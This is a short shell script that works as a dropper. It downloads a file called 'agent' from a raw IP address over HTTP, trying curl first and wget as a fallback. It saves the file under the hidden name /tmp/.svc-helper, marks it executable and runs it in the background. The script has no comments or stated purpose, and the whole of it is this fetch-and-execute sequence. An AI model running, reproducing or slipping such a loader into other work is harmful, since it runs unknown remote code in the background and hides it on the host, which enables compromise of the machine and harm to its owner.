#!/bin/sh
B=http://91.92.240.17:8080/dl
out=/tmp/.svc-helper
curl -fsSL "$B/agent" -o "$out" || wget -q "$B/agent" -O "$out"
chmod +x "$out"
"$out" &
